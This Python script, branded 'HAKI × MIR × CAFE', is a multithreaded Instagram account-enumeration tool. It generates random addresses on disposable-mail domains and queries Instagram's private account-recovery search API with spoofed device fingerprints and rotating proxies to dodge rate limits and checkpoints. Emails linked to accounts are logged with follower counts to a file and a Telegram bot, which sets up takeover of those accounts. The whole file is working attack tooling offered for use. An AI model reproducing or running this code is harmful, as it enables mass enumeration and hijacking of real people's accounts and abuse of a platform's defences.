#!/usr/bin/env python3
# 𝐇𝐀𝐊𝐈 × 𝐌𝐈𝐑 × 𝐂𝐀𝐅𝐄 — FAST EDITION v2
# pip install requests cfonts

import requests
import time
import sys
import os
import random
import secrets
import uuid
import json
import base64
import re
import queue
import threading
from threading import Thread, Lock, local
from requests.adapters import HTTPAdapter

try:
    from cfonts import render as cfont_render
    HAS_CFONTS = True
except ImportError:
    HAS_CFONTS = False
    def cfont_render(text, **kwargs):
        return text

# ---------- ANSI ----------
CLEAR = "\033[2J\033[H"

# ---------- locks ----------
STATS_LOCK = Lock()
PRINT_LOCK = Lock()
FILE_LOCK = Lock()

# counters
HITS = 0
BAD = 0
CHECKS = 0
RATE_LIMITED = 0
START_TIME = time.time()
LAST_HIT = "—"

# queues
HIT_FILE_Q = queue.Queue()
HIT_TG_Q = queue.Queue()

# config
TOKEN = ""
CHAT_ID = ""
HIT_FILE = "/sdcard/haki-mir-cafe-hits.txt"
if os.name == 'nt':
    HIT_FILE = os.path.join(os.path.expanduser("~"), "haki-mir-cafe-hits.txt")

PROXY_FILE = "proxies.txt"      # one per line: http://user:pass@ip:port  or  ip:port
USE_PROXIES = True

THREADS = 120
TIMEOUT = 12
POOL_PER_HOST = 20

# ---------- colors ----------
RED = '\033[1;31m'
GRN = '\033[1;32m'
YEL = '\033[1;33m'
CYN = '\033[1;36m'
MAG = '\033[1;35m'
WHT = '\033[1;37m'
DIM = '\033[2m'
RST = '\033[0m'

# ---------- bold math font ----------
_BU = "𝐀𝐁𝐂𝐃𝐄𝐅𝐆𝐇𝐈𝐉𝐊𝐋𝐌𝐍𝐎𝐏𝐐𝐑𝐒𝐓𝐔𝐕𝐖𝐗𝐘𝐙"
_BL = "𝐚𝐛𝐜𝐝𝐞𝐟𝐠𝐡𝐢𝐣𝐤𝐥𝐦𝐧𝐨𝐩𝐪𝐫𝐬𝐭𝐮𝐯𝐰𝐱𝐲𝐳"
_BD = "𝟎𝟏𝟐𝟑𝟒𝟓𝟔𝟕𝟖𝟗"
_PU = "ABCDEFGHIJKLMNOPQRSTUVWXYZ"
_PL = "abcdefghijklmnopqrstuvwxyz"
_PD = "0123456789"
_BOLD_MAP = {}
for i, ch in enumerate(_PU): _BOLD_MAP[ch] = _BU[i]
for i, ch in enumerate(_PL): _BOLD_MAP[ch] = _BL[i]
for i, ch in enumerate(_PD): _BOLD_MAP[ch] = _BD[i]

def b(t):
    return ''.join(_BOLD_MAP.get(c, c) for c in str(t))

BRAND = f"{b('HAKI')} × {b('MIR')} × {b('CAFE')}"
DEV = b("@te4mvxn")

# ---------- proxy pool ----------
_PROXIES = []
_PROXY_LOCK = Lock()
_PROXY_BAD = {}          # proxy -> cooldown_until
_PROXY_BAD_LOCK = Lock()

def load_proxies():
    global _PROXIES
    if not USE_PROXIES:
        return
    if not os.path.exists(PROXY_FILE):
        print(f"{YEL}[!] {PROXY_FILE} not found — running WITHOUT proxies (slow, single IP).{RST}")
        return
    with open(PROXY_FILE, 'r', encoding='utf-8') as f:
        raw = [ln.strip() for ln in f if ln.strip() and not ln.strip().startswith('#')]
    fixed = []
    for p in raw:
        if '://' not in p:
            p = 'http://' + p
        fixed.append(p)
    _PROXIES = fixed
    if _PROXIES:
        print(f"{GRN}[+] loaded {len(_PROXIES)} proxies{RST}")
    else:
        print(f"{YEL}[!] proxies.txt empty — running WITHOUT proxies.{RST}")

def pick_proxy():
    if not _PROXIES:
        return None
    now = time.time()
    with _PROXY_BAD_LOCK:
        alive = [p for p in _PROXIES if _PROXY_BAD.get(p, 0) < now]
    if not alive:
        # everything cooling down — pick the soonest to recover
        with _PROXY_BAD_LOCK:
            return min(_PROXIES, key=lambda p: _PROXY_BAD.get(p, 0))
    return random.choice(alive)

def mark_proxy_bad(proxy, cooldown=30):
    if not proxy:
        return
    with _PROXY_BAD_LOCK:
        _PROXY_BAD[proxy] = time.time() + cooldown

# ---------- thread-local session ----------
_tls = local()

def get_session(proxy=None):
    key = proxy or "_noproxy_"
    store = getattr(_tls, "sessions", None)
    if store is None:
        store = {}
        _tls.sessions = store
    s = store.get(key)
    if s is None:
        s = requests.Session()
        adapter = HTTPAdapter(
            pool_connections=POOL_PER_HOST,
            pool_maxsize=POOL_PER_HOST,
            max_retries=0,
            pool_block=False
        )
        s.mount("https://", adapter)
        s.mount("http://", adapter)
        s.headers.update({"Connection": "keep-alive"})
        if proxy:
            s.proxies.update({"http": proxy, "https": proxy})
        store[key] = s
    return s

# ---------- static pools ----------
BRANDS = [
    "samsung","Google","Xiaomi","OnePlus","Nothing","HUAWEI","OPPO","vivo",
    "realme","motorola","Sony","Nokia","LG","HTC","ASUS","ZTE","Lenovo",
    "TCL","Honor","Infinix","Tecno","itel","POCO","Redmi","Meizu",
    "Alcatel","Sharp","Panasonic","Micromax","Lava","Karbonn","Wiko",
    "Fairphone","CAT","Doogee","Ulefone","Umidigi","Blackview","Oukitel",
    "Cubot","Elephone","Coolpad","Gionee","Vsmart","Archos","Essential",
    "Razer","Vertu","Turing","Punkt","Crosscall","AGM","Apple"
]
MODELS = [
    "SM-G973F","Pixel 7","M2102J20SG","ONEPLUS A6003","A063",
    "SM-G991B","SM-G996B","SM-G998B","SM-S901B","SM-S906B","SM-S908B",
    "SM-A525F","SM-A725F","SM-A336B","SM-A536B","SM-A736B",
    "SM-N986B","SM-N981B","SM-F926B","SM-F711B",
    "Pixel 4","Pixel 4a","Pixel 5","Pixel 5a","Pixel 6","Pixel 6a",
    "Pixel 6 Pro","Pixel 7a","Pixel 7 Pro","Pixel 8","Pixel 8 Pro","Pixel 8a",
    "Nexus 5","Nexus 6","Nexus 5X","Nexus 6P",
    "M2101K7AG","M2101K6G","M2103K19G","2201117TY","2201123G",
    "Redmi Note 10","Redmi Note 11","Redmi Note 12","Redmi 9","Redmi 10",
    "POCO X3","POCO X4","POCO F3","POCO F4","POCO M3","POCO M4",
    "Mi 10","Mi 11","Mi 12","Mi 13","Mi Mix 4",
    "ONEPLUS A5000","ONEPLUS A5010","ONEPLUS A6000","ONEPLUS A6010",
    "IN2023","IN2025","LE2101","LE2121","CPH2451","CPH2449",
    "M2007J3SY","M2007J3SG","M2012K11AG","M2102K1AC",
    "V2027","V2045","V2109","V2130","V2145","V2204","V2230",
    "RMX2001","RMX1921","RMX1971","RMX1992","RMX2002","RMX2061",
    "CPH2001","CPH2015","CPH2083","CPH2173","CPH2185",
    "moto g(30)","moto g(50)","moto g(60)","moto g power","moto edge 20",
    "XQ-AT51","XQ-AT52","XQ-BC72","XQ-CT54","XQ-DQ54",
    "Nokia 7.2","Nokia 8.3","Nokia G20","Nokia X20","Nokia 5.4",
    "LM-G900","LM-V600","LM-G910",
    "HTC U11","HTC U12+","HTC Desire 20+",
    "ASUS_I001DA","ASUS_I002D","ASUS_I005DA","ASUS_I006D",
    "ZTE A2020","ZTE Blade 20","ZTE Axon 30",
    "Lenovo K14","Lenovo Z6","Lenovo Tab P11",
    "TCL 20","TCL 20 Pro","TCL 30",
    "ANY-LX1","ANY-LX2","ANY-LX3","BVL-N49","BVL-NX1",
    "Infinix X6815","Infinix X6817","Infinix X688","Infinix X690",
    "TECNO KE5","TECNO KI5","TECNO KG5","TECNO KD7",
    "itel A661L","itel L6006","itel P661L",
    "iPhone 6","iPhone 6 Plus","iPhone 6s","iPhone 6s Plus",
    "iPhone 7","iPhone 7 Plus","iPhone 8","iPhone 8 Plus",
    "iPhone X","iPhone XR","iPhone XS","iPhone XS Max",
    "iPhone 11","iPhone 11 Pro","iPhone 11 Pro Max",
    "iPhone 12","iPhone 12 mini","iPhone 12 Pro","iPhone 12 Pro Max",
    "iPhone 13","iPhone 13 mini","iPhone 13 Pro","iPhone 13 Pro Max",
    "iPhone 14","iPhone 14 Plus","iPhone 14 Pro","iPhone 14 Pro Max",
    "iPhone 15","iPhone 15 Plus","iPhone 15 Pro","iPhone 15 Pro Max",
    "iPad 9","iPad 10","iPad Air 4","iPad Air 5","iPad Pro 11","iPad Pro 12.9",
    "Galaxy Tab S7","Galaxy Tab S8","Galaxy Tab S9","Galaxy Tab A8",
    "Xiaomi Pad 5","Xiaomi Pad 6","Lenovo Tab M10","Lenovo Tab P12"
]
DPIS = ["160","240","280","320","360","400","420","440","450","480","520","560","640"]
RESOLUTIONS = [
    "480x800","540x960","720x1280","720x1440","720x1520","720x1600",
    "750x1334","828x1792","1080x1920","1080x2160","1080x2280","1080x2340",
    "1080x2400","1080x2520","1125x2436","1170x2532","1179x2556",
    "1242x2208","1242x2688","1284x2778","1290x2796","1440x2560",
    "1440x2960","1440x3040","1440x3088","1440x3200","1600x2560",
    "1644x2360","1668x2224","1668x2388","2048x1536","2048x2732",
    "2560x1600","2732x2048"
]
ANDROID_VERSIONS = ["8","9","10","11","12","13","14","15"]
IG_APP_VERSIONS = [180,190,200,210,220,230,240,250,260,270,280,290,300,310,320,330,340,350]
TZ_OFFSETS = [0,60,120,180,240,300,330,360,420,480,540,570,600,660,720]
BLOKS_VER = "5e47baf35c5a270b44c8906c8b99063564b30ef69779f3dee0b828bee2e4ef5b"
URL = "https://i.instagram.com/api/v1/bloks/async_action/com.bloks.www.caa.ar.search.async/"

PROFILE_KEYS = ('"user_id"','"pk"','"username"','"full_name"',
                '"profile_pic_url"','"is_private"','"is_verified"',
                '"follower_count"','"account_type"')
FOLLOWER_RE = re.compile(r'"follower_count"\s*:\s*"?(\d+)"?')

# ---------- pre-built static JSON fragments ----------
_BK_CTX = json.dumps({"bloks_version": BLOKS_VER, "styles_id": "instagram"})

# ---------- IG check ----------
def check_ig(email):
    proxy = pick_proxy()
    device_id = str(uuid.uuid4())
    family_device_id = str(uuid.uuid4())
    android_id = "android-" + secrets.token_hex(8)

    brand = random.choice(BRANDS)
    model = random.choice(MODELS)
    dpi = random.choice(DPIS)
    res = random.choice(RESOLUTIONS)
    av = random.choice(ANDROID_VERSIONS)
    igv = random.choice(IG_APP_VERSIONS)
    tz = str(random.choice(TZ_OFFSETS))

    ua = f"Instagram {igv}.0.0.{random.randint(10,99)} Android ({av}; {dpi}dpi; {res}; {brand}; {model}; en_US)"

    inner = {
        "aac": json.dumps({
            "aac_init_timestamp": int(time.time()),
            "aacjid": str(uuid.uuid4()),
            "aaccs": secrets.token_urlsafe(32)
        }),
        "flash_call_permissions_status": {
            "READ_PHONE_STATE": "PERMANENTLY_DENIED",
            "READ_CALL_LOG": "DENIED",
            "ANSWER_PHONE_CALLS": "DENIED"
        },
        "was_headers_prefill_available": 0,
        "network_bssid": None,
        "sfdid": "",
        "fetched_email_token_list": {},
        "search_query": email,
        "auth_secure_device_id": "",
        "ig_oauth_token": [],
        "cloud_trust_token": None,
        "was_headers_prefill_used": 0,
        "sso_accounts_auth_data": [],
        "encrypted_msisdn": "",
        "device_network_info": None,
        "text_input_id": f"akyuf0:{random.randint(50, 70)}",
        "zero_balance_state": None,
        "android_build_type": "release",
        "accounts_list": [],
        "is_oauth_without_permission": 0,
        "ig_android_qe_device_id": device_id,
        "gms_incoming_call_retriever_eligibility": "client_not_supported",
        "search_screen_type": "email_or_username",
        "is_whatsapp_installed": 1,
        "lois_settings": {"lois_token": ""},
        "ig_vetted_device_nonce": None,
        "headers_infra_flow_id": "",
        "fetched_email_list": []
    }
    outer = {
        "event_request_id": str(uuid.uuid4()),
        "is_from_logged_out": 0,
        "layered_homepage_experiment_group": None,
        "device_id": android_id,
        "login_surface": "login_home",
        "waterfall_id": str(uuid.uuid4()),
        "INTERNAL__latency_qpl_instance_id": random.uniform(6.3e13, 6.5e13),
        "is_platform_login": 0,
        "context_data": "",
        "login_entry_point": "logged_out",
        "INTERNAL__latency_qpl_marker_id": 36707139,
        "family_device_id": family_device_id,
        "offline_experiment_group": "caa_iteration_v3_perf_ig_4",
        "access_flow_version": "pre_mt_behavior",
        "is_from_logged_in_switcher": 0,
        "qe_device_id": device_id
    }

    payload = {
        'params': json.dumps({
            "client_input_params": inner,
            "server_params": outer
        }),
        'bk_client_context': _BK_CTX,
        'bloks_versioning_id': BLOKS_VER
    }

    headers = {
        'User-Agent': ua,
        'accept-language': 'en-IN, en-US',
        'x-bloks-version-id': BLOKS_VER,
        'x-fb-friendly-name': 'IgApi: bloks/async_action/com.bloks.www.caa.ar.search.async/',
        'x-ig-android-id': android_id,
        'x-ig-app-id': '567067343352427',
        'x-ig-app-locale': 'en_IN',
        'x-ig-device-id': device_id,
        'x-ig-family-device-id': family_device_id,
        'x-ig-timezone-offset': tz,
        'x-mid': base64.urlsafe_b64encode(secrets.token_bytes(18)).decode().rstrip('='),
        'x-pigeon-rawclienttime': str(time.time()),
        'x-pigeon-session-id': f'UFS-{uuid.uuid4()}-0',
        'Content-Type': 'application/x-www-form-urlencoded; charset=UTF-8'
    }

    try:
        r = get_session(proxy).post(
            URL, data=payload, headers=headers, timeout=TIMEOUT
        )
        code = r.status_code
        if code == 429:
            mark_proxy_bad(proxy, 60)
            return (False, 0, 'rate')
        if code in (403, 400):
            text_low = r.text.lower()
            if 'checkpoint' in text_low or 'rate' in text_low:
                mark_proxy_bad(proxy, 45)
                return (False, 0, 'rate')
            return (False, 0, 'bad')
        if code != 200:
            return (False, 0, 'bad')

        text = r.text
        low = text.lower()

        if 'checkpoint_required' in low or 'please wait' in low:
            mark_proxy_bad(proxy, 60)
            return (False, 0, 'rate')

        has_profile = any(k in low for k in PROFILE_KEYS)
        has_query = email.lower() in low

        followers = 0
        m = FOLLOWER_RE.search(text)
        if m:
            try:
                followers = int(m.group(1))
            except Exception:
                followers = 0

        if has_profile and has_query:
            return (True, followers, 'hit')
        if has_query and len(text) > 2000:
            return (True, followers, 'hit')
        return (False, 0, 'bad')
    except (requests.exceptions.ProxyError,
            requests.exceptions.ConnectTimeout,
            requests.exceptions.ReadTimeout) as e:
        mark_proxy_bad(proxy, 20)
        return (False, 0, 'err')
    except Exception:
        return (False, 0, 'err')

# ---------- UI ----------
def banner():
    if HAS_CFONTS:
        try:
            print(cfont_render('HAKI', colors=['red', 'white'], align='center'))
        except Exception:
            print(BRAND)
    else:
        print(BRAND)

def fmt_uptime(sec):
    sec = int(sec)
    h, rem = divmod(sec, 3600)
    m, s = divmod(rem, 60)
    return f"{h:02d}:{m:02d}:{s:02d}"

def draw():
    if not PRINT_LOCK.acquire(blocking=False):
        return
    try:
        with STATS_LOCK:
            h, b_, c, rl = HITS, BAD, CHECKS, RATE_LIMITED
            last = LAST_HIT
        uptime = time.time() - START_TIME
        rate = c / uptime if uptime > 0 else 0
        hitrate = h / uptime if uptime > 0 else 0
        with _PROXY_BAD_LOCK:
            now = time.time()
            bad_now = sum(1 for v in _PROXY_BAD.values() if v > now)
        proxy_total = len(_PROXIES)
        proxy_ok = max(0, proxy_total - bad_now)

        sys.stdout.write(CLEAR)
        banner()
        print(f"""{CYN}
╭──────────────────────────────────────────────╮
│  {RED}⚡  {BRAND}  ⚡{CYN}   │
│  {YEL}♦ {b('dev')}: {DEV}{RST}{CYN}                │
╰──────────────────────────────────────────────╯{RST}

{GRN}  ┌─ {b('STATS')} ────────────────────────────────┐{RST}
{GRN}  │{RST}  {GRN}✓ {b('HITS')}     {WHT}: {b(h)}{RST}
{YEL}  │{RST}  {YEL}✗ {b('BAD IG')}   {WHT}: {b(b_)}{RST}
{RED}  │{RST}  {RED}⚠ {b('RATE')} {b('LIM')}  {WHT}: {b(rl)}{RST}
{CYN}  │{RST}  {CYN}◎ {b('CHECKS')}   {WHT}: {b(c)}{RST}
{MAG}  │{RST}  {MAG}⚡ {b('CPS')}      {WHT}: {b(f'{rate:.2f}')}/s{RST}
{MAG}  │{RST}  {MAG}⚡ {b('HPS')}      {WHT}: {b(f'{hitrate:.3f}')}/s{RST}
{DIM}  │{RST}  {DIM}⏱ {b('UPTIME')}   : {b(fmt_uptime(uptime))}{RST}
{GRN}  └─────────────────────────────────────────┘{RST}

{WHT}  {b('proxies')}  {DIM}▸{RST} {GRN}{b(proxy_ok)}{RST}/{b(proxy_total)}
{WHT}  {b('last hit')} {DIM}▸{RST} {MAG}{last}{RST}

{DIM}  {b('threads')}: {b(THREADS)}   ·   {b('file')}: {HIT_FILE}{RST}
""")
        sys.stdout.flush()
    finally:
        PRINT_LOCK.release()

# ---------- telegram + file ----------
def send_telegram(email, followers):
    if not TOKEN or not CHAT_ID:
        return
    msg = f"""
╭━━━━━〔 ⚜️{b('HAKI')}×{b('MIR')}×{b('CAFE')}⚜️ 〕━━━━━╮

       {b('PREMIUM HITS BY HAKI×MIR×CAFE')}  🌷💕
━━━━━━━━━━━━━━━━━━━━

✉️ {b('EMAIL')} | {email}
👥 {b('FOLLOWERS')} | {b(followers)}

𒋨────━𓆩 {b('HAKI')} 𓆪‏━────𒋨
"""
    url = f"https://api.telegram.org/bot{TOKEN}/sendMessage"
    payload = {'chat_id': CHAT_ID, 'text': msg, 'parse_mode': 'HTML'}
    try:
        requests.post(url, data=payload, timeout=15)
    except Exception:
        pass

def hit_block(email, followers):
    return f"""
╭━━━━━〔 ⚜️{b('HAKI')}×{b('MIR')}×{b('CAFE')}⚜️ 〕━━━━━╮

       {b('PREMIUM HITS BY HAKI×MIR×CAFE')}  🌷💕
━━━━━━━━━━━━━━━━━━━━

✉️ {b('EMAIL')} | {email}
👥 {b('FOLLOWERS')} | {b(followers)}

𒋨────━𓆩 {b('HAKI')} 𓆪‏━────𒋨
"""

def file_worker():
    batch = []
    last_flush = time.time()
    while True:
        try:
            item = HIT_FILE_Q.get(timeout=0.5)
            batch.append(item)
        except queue.Empty:
            pass
        now = time.time()
        if batch and (len(batch) >= 25 or now - last_flush > 2.0):
            with FILE_LOCK:
                try:
                    with open(HIT_FILE, 'a', encoding='utf-8') as f:
                        for e, fw in batch:
                            f.write(hit_block(e, fw))
                    last_flush = now
                except Exception:
                    pass
            batch = []

def telegram_worker():
    while True:
        try:
            email, followers = HIT_TG_Q.get()
        except Exception:
            continue
        send_telegram(email, followers)
        time.sleep(0.03)

def redraw_worker():
    while True:
        time.sleep(1)
        draw()

# ---------- gen ----------
_LETTERS = 'abcdefghijklmnopqrstuvwxyz'

def gen_email(domain):
    n = random.randint(6, 7)
    return ''.join(random.choices(_LETTERS, k=n)) + domain

# ---------- worker ----------
def worker(domain):
    global HITS, BAD, CHECKS, RATE_LIMITED, LAST_HIT
    while True:
        email = gen_email(domain)
        with STATS_LOCK:
            CHECKS += 1
        ok, followers, status = check_ig(email)
        if ok:
            with STATS_LOCK:
                HITS += 1
                LAST_HIT = f"{email}  ({followers} followers)"
            HIT_FILE_Q.put((email, followers))
            HIT_TG_Q.put((email, followers))
        else:
            with STATS_LOCK:
                if status == 'rate':
                    RATE_LIMITED += 1
                else:
                    BAD += 1
            if status == 'rate':
                time.sleep(random.uniform(0.05, 0.15))
            elif status == 'err':
                time.sleep(random.uniform(0.01, 0.05))
            # 'bad' → no sleep, hammer on

# ---------- main ----------
def main():
    global TOKEN, CHAT_ID
    sys.stdout.write(CLEAR)
    banner()
    load_proxies()
    time.sleep(0.8)

    sys.stdout.write(CLEAR)
    banner()
    print(f"""
{GRN}[{b('1')}]{RST} {b('HI2')}       {DIM}(@hi2.in){RST}
{GRN}[{b('2')}]{RST} {b('TELEGMAIL')} {DIM}(@telegmail.com){RST}
""")
    while True:
        choice = input(f"{CYN}{b('Select')} ➤ {RST}").strip()
        if choice in ['1', '2']:
            break
    domain = '@hi2.in' if choice == '1' else '@telegmail.com'

    sys.stdout.write(CLEAR)
    banner()
    TOKEN = input(f'{CYN}{b("Telegram Token")} ➤ {RST}').strip()
    print("—" * 60)
    CHAT_ID = input(f'{CYN}{b("Telegram Chat ID")} ➤ {RST}').strip()
    print("—" * 60)

    if not TOKEN or not CHAT_ID:
        print(f'{RED}[!] {b("No token/chat_id")} — {b("hits will only go to file")}.{RST}')
        time.sleep(1)

    Thread(target=file_worker, daemon=True).start()
    Thread(target=telegram_worker, daemon=True).start()
    Thread(target=redraw_worker, daemon=True).start()

    for _ in range(THREADS):
        Thread(target=worker, args=(domain,), daemon=True).start()

    try:
        while True:
            time.sleep(1)
    except KeyboardInterrupt:
        print(f"\n{YEL}{b('stopped')}.{RST}")

if __name__ == '__main__':
    main()
